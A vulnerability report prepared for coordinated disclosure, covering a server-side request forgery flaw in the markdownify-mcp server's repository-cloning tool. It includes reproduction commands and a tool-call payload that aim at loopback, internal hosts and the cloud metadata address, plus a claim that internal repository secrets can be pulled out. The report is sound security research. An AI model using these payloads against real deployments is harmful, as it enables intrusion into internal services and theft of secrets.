# Vulnerability Details — paste into VulnCheck "Vulnerability Details"

**Severity:** High
**CVSS 3.1:** 8.2 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N`
Calculator: https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N
**CWE:** CWE-918 (Server-Side Request Forgery), CWE-20

## Summary

`mcp-markdownify-server` (zcaceres/markdownify-mcp) v1.1.0 exposes an MCP tool `git-repo-to-markdown` that clones a caller-supplied Git URL via repomix. The URL is validated by `validateRepoUrl()` (`src/utils.ts:71`), which checks only that the value parses as a Git remote and uses an http(s)-ish scheme — it performs **no destination validation** (no private-IP, loopback, link-local, or DNS-resolution check). The sibling fetch tools are protected by `validateUrl()` (`src/utils.ts:59`), which does apply `private-ip`. The repo-clone path was added later (upstream issue #35) and never received the same egress control.

## Reproduction

Prereqs: clone https://github.com/zcaceres/markdownify-mcp @ 024f97cea9a94cd842c445eea4503c442c79bd71, `bun install` (or `npm install`).

1. Confirm acceptance of internal destinations:

```
node --input-type=module -e "
import { isValidRemoteValue } from 'repomix';
for (const u of ['https://127.0.0.1/o/r','https://169.254.169.254/x/y','https://localhost:3000/g/u/r','https://10.0.0.5/i/r.git'])
  console.log(isValidRemoteValue(u), u);
"
# -> true for every internal URL; validateRepoUrl() does not throw
```

2. Connection proof — start any listener on 127.0.0.1, then run the exact repomix invocation `Markdownify.fromRepo` builds:

```
python3 -m http.server 18998 --bind 127.0.0.1 &
./node_modules/.bin/repomix --remote https://127.0.0.1:18998/owner/repo \
  --style markdown --stdout --quiet
# listener logs inbound git TLS ClientHello (git ls-remote)
```

3. Full chain: invoke MCP tool `git-repo-to-markdown` with `{"url": "https://<internal-host>/<owner>/<repo>"}`.

Runnable, assertion-gated PoC: `poc/poc.sh` in the report repository.

## Impact

- Blind SSRF: git smart-HTTP requests (`GET /<o>/<r>/info/refs?service=git-upload-pack`) reach arbitrary internal HTTPS services from the MCP server's network position (internal admin panels, APIs, cloud metadata endpoints).
- Non-blind exfiltration — VERIFIED 2026-11-24: against internal Git hosting (Gitea, GitLab, GitHub Enterprise, git-http-backend) `git clone` succeeds and repomix returns repository file contents in the tool output — internal source code readable through a tool annotated `readOnlyHint: true`. Reproduced end-to-end against a git-http-backend instance on loopback; `secrets.env` contents appear in the Markdown output (evidence: `repomix-exfil-output.md`).
- scp-style `git@host:path` URLs also pass (SSH :22); already reported upstream in open PR #135, noted for completeness.
- Affected deployments: self-hosted MCP agents on corporate machines or cloud VMs — the common case.

## Suggested fix

Apply the same destination policy used by `safeFetch`/`validateUrl` to repo URLs: scheme allowlist + private/loopback/link-local literal check + DNS resolution check, re-validated for every remote repomix contacts. Reject `git@` scp-style and non-https schemes. Prefer a shared `assertPublicDestination()` helper for all egress paths.

## Disclosure timeline (UTC)

- 2026-11-24 — finding verified live against upstream HEAD 024f97c (v1.1.0, latest); blind SSRF (loopback connection) AND non-blind exfil (internal repo contents returned in output) both reproduced
- <vendor contact date — pending>
- <+72h> — vendor acknowledgement deadline per coordinated-disclosure window

## Reporting & AI use

Reporter: Teycir. Analysis and report drafting were LLM-assisted; the reporter executed and verified the PoC live. Not previously reported to the supplier. Not previously requested from MITRE. Reproduction package: <REPORT-REPO-URL> (public at time of submission).
